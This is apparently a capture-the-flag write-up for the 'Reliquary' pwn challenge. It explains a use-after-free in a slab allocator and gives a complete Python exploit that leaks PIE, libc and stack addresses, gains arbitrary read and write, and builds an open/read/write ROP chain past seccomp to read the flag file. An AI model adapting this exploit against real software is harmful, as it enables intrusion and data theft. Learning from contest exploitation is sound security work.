# BYPASS CTF 2026-27 Quals - [Pwn] Reliquary

| Category | Points | Solved |
|---|---|---|
| Pwn | 150 | 2026-12-27 06:09 KST |

### Description

> An old reliquary service still runs, cataloguing its relics long after the keepers abandoned it. One relic was never meant to leave the vault — retrieve it.
>
> `nc <server> 9101`

<br>

### Analysis

It is a binary with a forge, inspect, reforge and discard menu.

All the protections are on.

![Protections](img/01.png)

Instead of malloc, it uses a slab that hands out 256 cells of 0x30 bytes kept in `.bss`.

Each relic takes one cell for the struct `{next, size, ptr}` and one cell for its data.

Looking at discard, it only puts the two cells on the freelist and does not clear the slot array.

UAF is possible.

![discard](img/02.png)

Inspecting a discarded relic again showed a slab address in the first 8 bytes.

![UAF leak](img/03.png)

The seccomp allowlist does not have `execve`, but it has `open`, `read` and `write`.

I have to read the file instead of getting a shell.

<br>

### Exploit

The freelist gives out the cell that went in last first.

Forging again after a discard puts the new data where slot 0's old struct was.

Slot 1 can change the `size` and `ptr` of slot 0, which gives arbitrary read and write.

I got the libc address from the GOT and the stack address from `environ`, and wrote a ROP chain at main's return address.

Since I write straight to the return address, I only read the canary to check it and did not touch it.

I called `close(0)` first so that the fd returned by `open` is 0.

```python
forge(0x30,b'A'*0x30)            # slot0: struct slab0, data slab1
discard(0)
pie=u64(inspect(0,0x30)[:8])-0x40e0
log.success('PIE  %#x',pie); assert pie&0xfff==0
rel=lambda p,n: p64(0)+p64(n)+p64(p)
forge(0x18,rel(pie+0x3f88,8))    # slot1: struct slab1, data slab0 (= slot0 struct)
def rd(p,n): reforge(1,rel(p,n)); return inspect(0,n)
def wr(p,d): reforge(1,rel(p,len(d))); reforge(0,d)
libc.address=u64(inspect(0,8))-libc.sym.puts
log.success('libc %#x',libc.address); assert libc.address&0xfff==0
env=u64(rd(libc.sym.environ,8))
log.success('environ %#x',env)
base=env-0x400
st=rd(base,0x400)
# __libc_start_call_main: address right after call rax (0x29d90 in the attached libc)
off=st.find(p64(libc.address+0x29d90)); assert off>=0,'main ret not found'
ret=base+off
canary=u64(rd(ret-0x40,8))
log.success('main ret %#x canary %#x',ret,canary); assert canary&0xff==0
# ...
def g(a): return next(libc.search(asm(a),executable=True))
rdi,rsi,rdx2=g('pop rdi;ret'),g('pop rsi;ret'),g('pop rdx;pop rbx;ret')
buf=pie+0x6000
def call(f,a=0,b=0,c=0): return p64(rdi)+p64(a)+p64(rsi)+p64(b)+p64(rdx2)+p64(c)+p64(0)+p64(f)
wr(buf,path+b'\0')
wr(buf+0x100,b'OPEN_FAILED'.ljust(0x20,b'.'))
rop =call(libc.sym.close,0)
rop+=call(libc.sym.open,buf,0,0)          # fd 0
rop+=call(libc.sym.read,0,buf+0x100,0x800)
rop+=call(libc.sym.write,1,buf+0x100,0x800)
rop+=call(libc.sym._exit,0)
wr(ret,rop)
io.send(b'5\n')
```

`forge`, `inspect`, `reforge` and `discard` are functions that send the menu number and values, `libc` is the attached libc, and `path` is the name of the file to read.

I ran it locally first with the attached ld and libc, then sent it to the remote with `path` set to `flag.txt`, and the flag came out on the first try.

```text
[+] PIE  0x5833d7a05000
[+] libc 0x792897fac000
[+] environ 0x7fffacf7c958
[+] main ret 0x7fffacf7c838 canary 0x4b7d6ef5bb1e3600
...
flag.txt => b'BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}\n'
```

flag is

***BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}***
